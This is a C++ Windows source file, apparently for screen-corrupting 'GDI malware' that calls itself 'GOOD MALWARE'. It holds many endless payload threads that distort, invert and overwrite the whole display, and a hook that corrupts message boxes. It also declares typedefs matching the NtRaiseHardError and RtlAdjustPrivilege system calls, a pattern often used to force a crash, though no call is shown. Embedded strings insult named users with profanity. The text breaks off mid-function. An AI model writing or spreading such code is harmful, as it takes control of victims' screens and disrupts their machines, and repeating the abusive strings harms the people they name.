// JHKFJJFJ.cpp : Defines the entry point for the application.
//

#include "JHKFJJFJ.h"
#include "noskidrec.h"

#include <iostream>
#include <stdio.h>
#include <windows.h>
#include <windowsx.h>
#include <math.h>
#include <stdlib.h>
#include <time.h>
#include <conio.h>
#include <windef.h>
#include <fstream>
#include <cstdlib>
#include <cstdint>
#include <memory>
#include <iosfwd>
#include <string>
#include <memory>
#include <stdio.h>
#include <tchar.h>
#include <ctime>
#include <cmath>
#define M_PI 3.1415926535897932384626433832795028841971
#define RndRGB (RGB(rand() % 256, rand() % 256, rand() % 256))
#define StuffedMelonRGB (RGB(58, 125, 26))
#define RGBBRUSH (DWORD)0x1900ac010e
#pragma comment(lib, "Winmm.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "msimg32.lib")
//#pragma comment( linker, "/subsystem:\"windows\" /entry:\"mainCRTStartup\"" )
#define DESKTOP_WINDOW ((HWND)0)
using namespace std;
typedef NTSTATUS(NTAPI* NRHEdef)(NTSTATUS, ULONG, ULONG, PULONG, ULONG, PULONG);
typedef NTSTATUS(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef union _RGBQUAD {
	COLORREF rgb;
	struct {
		BYTE r;
		BYTE g;
		BYTE b;
		BYTE Reserved;
	};
}_RGBQUAD, * PRGBQUAD;
typedef struct
{
	FLOAT h;
	FLOAT s;
	FLOAT l;
} HSL;
typedef union ColorTemp {
	COLORREF rgb;
	struct {
		BYTE b;
		BYTE g;
		BYTE r;
		BYTE unused;
	};
} *ColorTemps;

int stage = 0;
int r = 0, g = 0, b = 0;
COLORREF Hue(int shift) { //credits to Malsteve527 for the NEW hue function (better than GetMBR's)
	switch (stage) {
	case 0:
		r = 255;
		b = 0;
		g < 255 ? g += shift : stage++;
		break;
	case 1:
		g = 255;
		b = 0;
		r > 0 ? r -= shift : stage++;
		break;
	case 2:
		g = 255;
		r = 0;
		b < 255 ? b += shift : stage++;
		break;
	case 3:
		b = 255;
		r = 0;
		g > 0 ? g -= shift : stage++;
		break;
	case 4:
		b = 255;
		g = 0;
		r < 255 ? r += shift : stage++;
		break;
	case 5:
		r = 255;
		g = 0;
		b > 0 ? b -= shift : stage = 0;
		break;
	}

	return RGB(r, g, b);
}
namespace Colors
{
	//These HSL functions was made by Wipet, credits to him!

	HSL rgb2hsl(RGBQUAD rgb)
	{
		HSL hsl;

		BYTE r = rgb.rgbRed;
		BYTE g = rgb.rgbGreen;
		BYTE b = rgb.rgbBlue;

		FLOAT _r = (FLOAT)r / 255.f;
		FLOAT _g = (FLOAT)g / 255.f;
		FLOAT _b = (FLOAT)b / 255.f;

		FLOAT rgbMin = min(min(_r, _g), _b);
		FLOAT rgbMax = max(max(_r, _g), _b);

		FLOAT fDelta = rgbMax - rgbMin;
		FLOAT deltaR;
		FLOAT deltaG;
		FLOAT deltaB;

		FLOAT h = 0.f;
		FLOAT s = 0.f;
		FLOAT l = (FLOAT)((rgbMax + rgbMin) / 2.f);

		if (fDelta != 0.f)
		{
			s = l < .5f ? (FLOAT)(fDelta / (rgbMax + rgbMin)) : (FLOAT)(fDelta / (2.f - rgbMax - rgbMin));
			deltaR = (FLOAT)(((rgbMax - _r) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaG = (FLOAT)(((rgbMax - _g) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaB = (FLOAT)(((rgbMax - _b) / 6.f + (fDelta / 2.f)) / fDelta);

			if (_r == rgbMax)      h = deltaB - deltaG;
			else if (_g == rgbMax) h = (1.f / 3.f) + deltaR - deltaB;
			else if (_b == rgbMax) h = (2.f / 3.f) + deltaG - deltaR;
			if (h < 0.f)           h += 1.f;
			if (h > 1.f)           h -= 1.f;
		}

		hsl.h = h;
		hsl.s = s;
		hsl.l = l;
		return hsl;
	}

	RGBQUAD hsl2rgb(HSL hsl)
	{
		RGBQUAD rgb;

		FLOAT r = hsl.l;
		FLOAT g = hsl.l;
		FLOAT b = hsl.l;

		FLOAT h = hsl.h;
		FLOAT sl = hsl.s;
		FLOAT l = hsl.l;
		FLOAT v = (l <= .5f) ? (l * (1.f + sl)) : (l + sl - l * sl);

		FLOAT m;
		FLOAT sv;
		FLOAT fract;
		FLOAT vsf;
		FLOAT mid1;
		FLOAT mid2;

		INT sextant;

		if (v > 0.f)
		{
			m = l + l - v;
			sv = (v - m) / v;
			h *= 6.f;
			sextant = (INT)h;
			fract = h - sextant;
			vsf = v * sv * fract;
			mid1 = m + vsf;
			mid2 = v - vsf;

			switch (sextant)
			{
			case 0:
				r = v;
				g = mid1;
				b = m;
				break;
			case 1:
				r = mid2;
				g = v;
				b = m;
				break;
			case 2:
				r = m;
				g = v;
				b = mid1;
				break;
			case 3:
				r = m;
				g = mid2;
				b = v;
				break;
			case 4:
				r = mid1;
				g = m;
				b = v;
				break;
			case 5:
				r = v;
				g = m;
				b = mid2;
				break;
			}
		}

		rgb.rgbRed = (BYTE)(r * 255.f);
		rgb.rgbGreen = (BYTE)(g * 255.f);
		rgb.rgbBlue = (BYTE)(b * 255.f);

		return rgb;
	}
}
void InitDPI() {
	HMODULE hModule = LoadLibraryA("user32.dll");
	BOOL(WINAPI * SetProcessDPIAware)(VOID) = (BOOL(WINAPI*)(VOID))GetProcAddress(hModule, "SetProcessDPIAware");
	if (SetProcessDPIAware) {
		SetProcessDPIAware();
	}
	FreeLibrary(hModule);
}
int refreshscr() {
	HDC hdc = GetDC(0);
	int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
	RedrawWindow(NULL, NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN);
	InvalidateRect(0, 0, 0);
	BitBlt(hdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
	return 1;
}
VOID WINAPI MsgBoxCorruptionThread(HWND hwndMsgBox) {
	HDC hdc = GetDC(hwndMsgBox);
	RECT rect;
	GetWindowRect(hwndMsgBox, &rect);
	int w = rect.right - rect.left, h = rect.bottom - rect.top;
	double angle = 0; BLENDFUNCTION blur = { AC_SRC_OVER, 0, 5, 0 };
	while (true)
	{
		int w = rect.right - rect.left, h = rect.bottom - rect.top;
		HDC hdc = GetDC(hwndMsgBox), hcdc = CreateCompatibleDC(hdc);
		HBITMAP hBitmap = CreateCompatibleBitmap(hdc, w, h);
		SelectObject(hcdc, hBitmap);
		BitBlt(hcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
		for (int nindazhidazhidadazhi = 0; nindazhidazhidadazhi < 10; nindazhidazhidadazhi++) {
			HBRUSH hBrush = CreateSolidBrush(Hue(3));
			HPEN pen = CreatePen(PS_NULL, NULL, NULL);
			SelectObject(hcdc, hBrush);
			SelectObject(hcdc, pen);
			Rectangle(hcdc, 0, 0, w, h);
			DeleteObject(hBrush);
			DeleteObject(pen);
			GdiAlphaBlend(hdc, 0, 0, w, h, hcdc, 0, 0, w, h, blur);
			Sleep(250);
		}
		Sleep(250);
		ReleaseDC(0, hdc); ReleaseDC(0, hcdc);
		DeleteObject(hBitmap);
		DeleteDC(hcdc); DeleteDC(hdc);
	}
}
LRESULT CALLBACK msgBoxHook(int nCode, WPARAM wParam, LPARAM lParam) {
	if (nCode == HCBT_ACTIVATE) {
		HWND hwndMsgBox = (HWND)wParam;
		ShowWindow(hwndMsgBox, 5);
		HANDLE handle = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)MsgBoxCorruptionThread, hwndMsgBox, 0, NULL);
		return 0;
	}
	return CallNextHookEx(0, nCode, wParam, lParam);
}
DWORD xs;
VOID SeedXorshift32(DWORD dwSeed) {
	xs = dwSeed;
}
DWORD Xorshift32() {
	xs ^= xs << 13;
	xs ^= xs << 17;
	xs ^= xs << 5;
	return xs;
}
BOOL FilterBltEx(HDC hdc, int x, int y, int width, int height, COLORREF(*Filter)(COLORREF, int, int)) {
	if (!hdc || width <= 0 || height <= 0 || x < 0 || y < 0 || !Filter) {
		return FALSE;
	}
	HDC memDC = CreateCompatibleDC(hdc);
	if (!memDC) return FALSE;
	HBITMAP hMemBmp = CreateCompatibleBitmap(hdc, width, height);
	if (!hMemBmp) {
		DeleteDC(memDC);
		return FALSE;
	}
	HBITMAP hOldBmp = (HBITMAP)SelectObject(memDC, hMemBmp);
	if (!hOldBmp) {
		DeleteObject(hMemBmp);
		DeleteDC(memDC);
		return FALSE;
	}
	if (!BitBlt(memDC, 0, 0, width, height, hdc, x, y, SRCCOPY)) {
		SelectObject(memDC, hOldBmp);
		DeleteObject(hMemBmp);
		DeleteDC(memDC);
		return FALSE;
	}
	BITMAPINFO bmi;
	ZeroMemory(&bmi, sizeof(bmi));
	bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
	bmi.bmiHeader.biWidth = width;
	bmi.bmiHeader.biHeight = -height;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biBitCount = 24;
	bmi.bmiHeader.biCompression = BI_RGB;
	const DWORD rowBytes = ((width * 3 + 3) & ~3);
	BYTE* pPixels = (BYTE*)LocalAlloc(LPTR, rowBytes * height);
	if (!pPixels) {
		SelectObject(memDC, hOldBmp);
		DeleteObject(hMemBmp);
		DeleteDC(memDC);
		return FALSE;
	}
	BOOL success = FALSE;
	if (GetDIBits(memDC, hMemBmp, 0, height, pPixels, &bmi, DIB_RGB_COLORS)) {
		BYTE* pRow = pPixels;
		int actualY = y;
		for (int row = 0; row < height; ++row, pRow += rowBytes, actualY++) {
			BYTE* pPixel = pRow;
			int actualX = x;
			for (int col = 0; col < width; ++col, pPixel += 3, actualX++) {
				COLORREF original = RGB(pPixel[2], pPixel[1], pPixel[0]);  // BGR or RGB
				COLORREF filtered = Filter(original, actualX, actualY);
				pPixel[0] = GetBValue(filtered);
				pPixel[1] = GetGValue(filtered);
				pPixel[2] = GetRValue(filtered);
			}
		}
		if (SetDIBits(memDC, hMemBmp, 0, height, pPixels, &bmi, DIB_RGB_COLORS)) {
			success = BitBlt(hdc, x, y, width, height, memDC, 0, 0, SRCCOPY);
		}
	}
	LocalFree(pPixels);
	SelectObject(memDC, hOldBmp);
	DeleteObject(hMemBmp);
	DeleteDC(memDC);
	return success;
}
DWORD WINAPI drawbytebeat1(LPVOID lpParam) {
	while (true)
	{
		HDC hdc = GetWindowDC(0);
		FilterBltEx(hdc, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN), [](COLORREF c, int x, int y)->COLORREF {
			static int t = 0;
			t++;
			return ((t ^ t << 5) - (t * t >> 7));//cdm.exe like
			});
		ReleaseDC(0, hdc);
	}
}
DWORD WINAPI drawbytebeat2(LPVOID lpParam) {
	while (true)
	{
		HDC hdc = GetWindowDC(0);
		FilterBltEx(hdc, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN), [](COLORREF c, int x, int y)->COLORREF {
			static int t = 0;
			t++;
			return ((t * (((t >> 4) & (t >> 8)) ^ (t >> 10))));//credits to kapi
			});
		ReleaseDC(0, hdc);
	}
}

DWORD WINAPI Payload1(LPVOID lpvd)
{
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;

	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);

	INT i = 0;

	while (1)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

		RGBQUAD rgbquadCopy;

		for (int x = 0; x < w; x++)
		{
			for (int y = 0; y < h; y++)
			{
				int index = y * w + x;

				//int fx = (int)5 * i;

				rgbquad[index].rgbRed += 30;
				rgbquad[index].rgbGreen -= 20;
				rgbquad[index].rgbBlue += 10;
			}
		}

		i++;
		BitBlt(hdc, 0, 0, w, h, hdcCopy, 0, 10, SRCCOPY);
		BitBlt(hdc, 0, 0, w, h, hdcCopy, 0, -h + 10, SRCCOPY);
		ReleaseDC(NULL, hdc); DeleteDC(hdc);
	}

	return 0x00;
}

DWORD WINAPI Payload2(LPVOID lpParam) { // by crzxyminty, modified by me
	HDC hdc = GetDC(0);
	HDC hdcCopy = CreateCompatibleDC(hdc);    BITMAPINFO bmpi = { 0 };
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	int radius = 5.f; double angle = 0;
	while (1) {
		HDC hdc = GetDC(0);
		float x = (cos(angle)) * radius, y = (tan(angle)) * radius;
		HBRUSH brush = CreateHatchBrush(rand() % 7, RGB(rand() % 1000, rand() % 1000, rand() % 1000));
		SelectObject(hdc, brush);
		BitBlt(hdc, 0, 0, sw, sh, hdc, x, y, SRCPAINT);
		BitBlt(hdc, sw / 10, 0, sw, sh, hdc, x, y, SRCERASE);
		BitBlt(hdc, 0, 0, sw, sh, hdc, x, y, SRCINVERT);
		BitBlt(hdc, -sw / 10, 0, sw, sh, hdc, x, y, SRCINVERT);
		BitBlt(hdc, 0, 0, sw, sh, hdc, x, y, SRCERASE);
		BitBlt(hdc, 0, sh / 10, sw, sh, hdc, x, y, SRCINVERT);
		BitBlt(hdc, 0, 0, sw, sh, hdc, x, y, 0x94762639);
		BitBlt(hdc, 0, sh / 10, sw, sh, hdc, x, y, SRCINVERT);
		BitBlt(hdc, 0, 0, sw, sh, hdc, x, y, NOTSRCCOPY);



		DeleteObject(brush);
		ReleaseDC(0, hdc);
		angle = fmod(angle + M_PI / radius, M_PI * radius);
	}
}

DWORD WINAPI Payload3(LPVOID lpParam) {
	HDC hdcScreen = GetDC(0);
	HDC hdcMem = CreateCompatibleDC(hdcScreen);
	INT w = GetSystemMetrics(0);
	INT h = GetSystemMetrics(1);
	BITMAPINFO bmi = { 0 };
	PRGBQUAD rgbScreen = { 0 };
	bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
	bmi.bmiHeader.biBitCount = 32;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biWidth = w;
	bmi.bmiHeader.biHeight = h;
	HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
	SelectObject(hdcMem, hbmTemp);
	int v = 0;
	while (1) {
		hdcScreen = GetDC(0);
		BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCPAINT);
		for (INT i = 0; i < w * h; i++) {
			INT x = i % w, y = i / w;
			rgbScreen[i].rgb += (x * y) + v;
		}
		RECT rect;
		GetWindowRect(GetDesktopWindow(), &rect);
		POINT point[3];
		INT j = cos(v / 25.f) * 250 + tan(v / 12.5f) * 250;
		point[0].x = rect.left + j; point[0].y = rect.top - j;
		point[1].x = rect.right + j; point[1].y = rect.top + j;
		point[2].x = rect.left - j; point[2].y = rect.bottom - j;
		PlgBlt(hdcScreen, point, hdcScreen, rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top, NULL, 0, 0);
		v++;
		BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
		ReleaseDC(NULL, hdcScreen);
		DeleteDC(hdcScreen);
	}
}

DWORD WINAPI sines1(LPVOID lpParam) {
	HDC hdc = GetDC(0); HWND wnd = GetDesktopWindow();
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	double angle = 0;
	while (1) {
		hdc = GetDC(0);
		for (float i = 0; i < sw + sh; i += 0.99f) {
			int a = tan(angle) * 360;
			BitBlt(hdc, 0, i, sw, 1, hdc, a, i, NOTSRCCOPY);
			BitBlt(hdc, i, 0, 1, sh, hdc, i, a, NOTSRCERASE);
			angle += M_PI / 3;
			DeleteObject(&i); DeleteObject(&a);
		}
		ReleaseDC(wnd, hdc);
		DeleteDC(hdc); DeleteObject(&sw); DeleteObject(&sh); DeleteObject(&angle);
	}
}

DWORD WINAPI Payload4(LPVOID lpParam) {
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;

	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);

	INT i = 0;
	INT z = 0;

	DOUBLE angle = 0.f;

	while (1)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);

		RGBQUAD rgbquadCopy;

		for (int x = 0; x < w; x++)
		{
			for (int y = 0; y < h; y++)
			{
				int index = y * w + x;

				int cx = (x - (w / 2));
				int cy = (y - (h / 2));

				int zx = cos(angle) * cx - sin(angle) * cy;
				int zy = sin(angle) * cx + cos(angle) * cy;

				int fx = i * (x ^ y + x);

				rgbquad[index].rgbRed += (fx);
				rgbquad[index].rgbGreen += fx + (1 + (1 / 100));
				rgbquad[index].rgbRed += fx - (1 * (1 / 50));
				rgbquad[index].rgbBlue += (fx + 16);
			}
		}

		i++;
		angle += 0.01f;
		z += 2;
		StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
		ReleaseDC(NULL, hdc);
		DeleteDC(hdc);
	}
}

DWORD WINAPI Payload5(LPVOID lpParam) { // by syexunii
	HDC desk = GetDC(0); HWND wnd = GetDesktopWindow();
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	BITMAPINFO bmi = { 40, sw, sh, 1, 24 };
	PRGBTRIPLE rgbtriple;
	for (;;) {
		desk = GetDC(0);
		HDC deskMem = CreateCompatibleDC(desk);
		HBITMAP scr = CreateDIBSection(desk, &bmi, 0, (void**)&rgbtriple, 0, 0);
		SelectObject(deskMem, scr);
		BitBlt(deskMem, 0, 0, sw, sh, desk, 0, 0, SRCCOPY);
		for (int i = 0; i < sw * sh; i++) {
			int x = i % sw, y = i / sh, t = y ^ y | x;
			rgbtriple[i].rgbtRed -= GetRValue(i) - (x ^ y);
			rgbtriple[i].rgbtGreen += GetGValue(i) & (x + y);
			rgbtriple[i].rgbtBlue -= GetBValue(i) | (x & y);
		}
		BitBlt(desk, 0, 0, sw, sh, deskMem, 0, 0, SRCCOPY);
		ReleaseDC(wnd, desk);
		DeleteDC(desk);
		DeleteDC(deskMem);
		DeleteObject(scr);
		DeleteObject(wnd);
		DeleteObject(rgbtriple);
		DeleteObject(&sw);
		DeleteObject(&sh);
		DeleteObject(&bmi);
	}
}

DWORD WINAPI Payload6(LPVOID lpParam) {
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;

	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);

	INT i = 0;
	DOUBLE angle = 0.f;

	int ws = w / 1;
	int hs = h / 1;

	DWORD startTime = GetTickCount();

	while (true)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, ws, hs, hdc, 0, 0, w, h, SRCAND);

		RGBQUAD rgbquadCopy;

		for (int x = 0; x < w; x++)
		{
			for (int y = 0; y < h; y++)
			{
				int index = y * w + x;

				int cx = (x - (w / 2));
				int cy = (y - (h / 2));

				int zx = cos(angle) * cx - sin(angle) * cy;
				int zy = tan(angle) * cx + cos(angle) * cy;

				int fx = ((zx - i * 15) & (zy + i * 10)) / 50;

				rgbquad[index].rgbRed ^= (fx + 16);
				rgbquad[index].rgbGreen ^= (fx - 32);
				rgbquad[index].rgbBlue ^= (fx + 64);
			}
		}

		i++; angle += 0.071f;
		StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, ws, hs, SRCCOPY);
		BitBlt(hdc, rand() % 2, rand() % 2, w, h, hdc, rand() % 2, rand() % 2, SRCCOPY);
		ReleaseDC(NULL, hdc);
		DeleteDC(hdc);
	}

	return 0;
}

DWORD WINAPI Payload7(LPVOID lpParam) {
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;

	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);

	INT i = 0;
	DOUBLE angle = 0.f;

	int ws = w / 1;
	int hs = h / 1;

	DWORD startTime = GetTickCount();

	while (true)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, ws, hs, hdc, 0, 0, w, h, SRCCOPY);

		RGBQUAD rgbquadCopy;

		for (int x = 0; x < w; x++)
		{
			for (int y = 0; y < h; y++)
			{
				int index = y * w + x;

				int cx = (x - (ws * 1.5));
				int cy = (y - (hs * 1.75));

				int zx = cos(angle) * cx - atan(tan(angle)) * cy;
				int zy = sin(angle) * cx + cos(angle) * cy;

				int fx = zx + (zy + i * 5) + (zx + i * 7) ^ (zy + i * 7);

				rgbquad[index].rgbRed ^= fx + 10;
				rgbquad[index].rgbGreen ^= fx + i + 15;
				rgbquad[index].rgbBlue ^= fx + i * 2;
			}
		}

		i++; angle += 0.01f;
		StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, ws, hs, SRCERASE);
		//BitBlt(hdc, rand() % 2, rand() % 2, w, h, hdc, rand() % 2, rand() % 2, SRCCOPY);
		ReleaseDC(NULL, hdc);
		DeleteDC(hdc);
	}

	return 0;
}



DWORD WINAPI Payload8(LPVOID lpParam) {
	while (true) {
		HDC hdc = GetDC(0);
		int w = GetSystemMetrics(0);
		int h = GetSystemMetrics(1);
		BitBlt(hdc, 5, rand() % 5, w, rand() % h, hdc, 0, 0, NOTSRCCOPY);
		HBRUSH hbsh = CreateSolidBrush(Hue(3));
		SelectObject(hdc, hbsh);
		PatBlt(hdc, 0, 0, w, h, PATINVERT);
		BitBlt(hdc, 50, 0, w, h, hdc, 0, 0, SRCCOPY);
		BitBlt(hdc, 0, 40, w, h, hdc, 0, 0, SRCAND);
		HRGN hrgn = CreateRectRgn(rand() % w, rand() % h, rand() % w, rand() % h);
		InvertRgn(hdc, hrgn);
		ReleaseDC(0, hdc);
		DeleteObject(hbsh);
		Sleep(1);
	}
}

DWORD WINAPI Payload9(LPVOID lpParam) {
	while (true) {
		HDC hdc = GetDC(0);
		int w = GetSystemMetrics(0);
		int h = GetSystemMetrics(1);
		HBRUSH hbsh = CreateSolidBrush(Hue(3));
		SelectObject(hdc, hbsh);
		BitBlt(hdc, 0, -45, w, h, hdc, 0, 0, 0x1900AC010E);
		BitBlt(hdc, 0, h + -45, w, h, hdc, 0, 0, 0x1900AC010E);
		BitBlt(hdc, 45, 0, w, h, hdc, 0, 0, SRCPAINT);
		BitBlt(hdc, w + -45, 0, w, h, hdc, 0, 0, SRCAND);
		SetTextColor(hdc, Hue(3));
		SetBkColor(hdc, RGB(0, 0, 0));
		TextOutW(hdc, rand() % w, rand() % h, L"hal.dll", wcslen(L"hal.dll"));
		TextOutW(hdc, rand() % w, rand() % h, L"imageres.dll", wcslen(L"imageres.dll"));
		TextOutW(hdc, rand() % w, rand() % h, L"explorer.exe", wcslen(L"explorer.exe"));
		TextOutW(hdc, rand() % w, rand() % h, L"logonui.exe", wcslen(L"logonui.exe"));
		TextOutW(hdc, rand() % w, rand() % h, L"winlogon.exe", wcslen(L"winlogon.exe"));
		TextOutW(hdc, rand() % w, rand() % h, L"ci.dll", wcslen(L"ci.dll"));
		TextOutW(hdc, rand() % w, rand() % h, L"cmmon32.exe", wcslen(L"cmmon32.exe"));
		TextOutW(hdc, rand() % w, rand() % h, L"shell32.dll", wcslen(L"shell32.dll"));
		DeleteObject(hbsh);
		ReleaseDC(0, hdc);
		Sleep(1);
	}
}

DWORD WINAPI textout(LPVOID lpParam) { // by syexunii
	HDC hdc = GetDC(NULL);
	HDC hcdc = CreateCompatibleDC(hdc);

	int w = GetSystemMetrics(SM_CXSCREEN);
	int h = GetSystemMetrics(SM_CYSCREEN);

	LPCSTR text[10] = {
		"JHKFJJFJ.exe",
		"Underwater Tiny Kong",
		"MohammedHadeedNoori",
		"NO NO NO SKID",
		"GOOD MALWARE",
		"FUCK YOU X0ANIX OR X0RANIX!!!",
		"I HATE ULTRADASHER965",
		"NO SKIF!?",
		"GO WORST PIECE OF SHIT, BIG GUY!!!",
		"NO SKUD."
	};

	while (1)
	{
		HDC hdc = GetDC(NULL);
		HBITMAP hBitmap = CreateCompatibleBitmap(hdc, w, h);
		SelectObject(hcdc, hBitmap);

		BitBlt(hcdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
		SetBkColor(hcdc, RGB(rand() % 255, rand() % 255, rand() % 255));
		SetTextColor(hcdc, Hue(3));

		HFONT font = CreateFontA(30, 20, 360 - rand() % 720, 0, FW_NORMAL, 0, 0, 0, ANSI_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, FF_DONTCARE, "Georgia");
		SelectObject(hcdc, font);

		int tmp = rand() % 10;
		TextOutA(hcdc, rand() % w, rand() % h, text[tmp], lstrlenA(text[tmp]));

		BitBlt(hdc, 0, 0, w, h, hcdc, 0, 0, SRCCOPY);
		ReleaseDC(NULL, hdc);
		DeleteObject(font);
		DeleteObject(hBitmap);
		Sleep(1);
	}
}

DWORD WINAPI Payload10(LPVOID lpParam) {
	while (true) {
		HDC hdc = GetDC(0);
		int w = GetSystemMetrics(0);
		int h = GetSystemMetrics(1);
		BitBlt(hdc, 5, rand() % 5, w, rand() % h, hdc, 0, 0, SRCCOPY);
		HFONT hfnt = CreateFontA(40, 40, rand() % 36, 0, 200, 1, 1, 0, 0, 0, 0, 0, 0, "Arial");
		SelectObject(hdc, hfnt);
		SetTextColor(hdc, Hue(3));
		SetBkColor(hdc, RGB(rand() % 245, rand() % 245, rand() % 255));
		HBRUSH hbsh = CreateSolidBrush(rand() % 255 & 255);
		SelectObject(hdc, hbsh);
		PatBlt(hdc, 0, 0, w, h, PATINVERT);
		BitBlt(hdc, 0, 0x28, w, h, hdc, 0, 0, SRCPAINT);
		BitBlt(hdc, rand() % 30, rand() % 30, w, h, hdc, rand() % 30, rand() % 30, SRCCOPY);
		StretchBlt(hdc, 30, 0, w + 30, h, hdc, 0, 0, 40, h + 40, SRCCOPY);
		BitBlt(hdc, 0xf, 0, w, h, hdc, 0, 0, SRCCOPY);
		BitBlt(hdc, w + -0xf, 0, w, h, hdc, 0, 0, NOTSRCCOPY);
		HPEN pen = CreatePen(0, 15, Hue(3));
		SelectObject(hdc, pen);
		Pie(hdc, rand() % w, rand() % h, rand() % w, rand() % h, 30, 30, 30, 30);
		SelectObject(hdc, hbsh);
		LPCSTR text = "I HATE ULTRADASHER965";
		LPCSTR text1 = "I HATE CHRISRM380!!!";
		LPCSTR text2 = "N17PRO3426 NEED STOP EDITING";
		LPCSTR text3 = "DO NOT SAY SKIDDED NOW!!!!!";
		TextOutA(hdc, rand() % w, rand() % h, text, strlen(text));
		TextOutA(hdc, rand() % w, rand() % h, text1, strlen(text1));
		TextOutA(hdc, rand() % w, rand() % h, text2, strlen(text2));
		TextOutA(hdc, rand() % w, rand() % h, text3, strlen(text3));
		DeleteObject(hbsh);
		DeleteObject(hfnt);
		ReleaseDC(0, hdc);
		Sleep(10);
	}
}

DWORD WINAPI LittleShitBlue(LPVOID lpvd)
{
	//Credits to ArTicZera and Rekto
	HDC hdc = GetDC(NULL);
	HDC dcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);

	BITMAPINFO bmpi = { 0 };
	BLENDFUNCTION blur;
	HBITMAP bmp;

	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;

	bmp = CreateDIBSection(hdc, &bmpi, 0, 0, NULL, 0);
	SelectObject(dcCopy, bmp);

	blur.BlendOp = AC_SRC_OVER;
	blur.BlendFlags = 0;
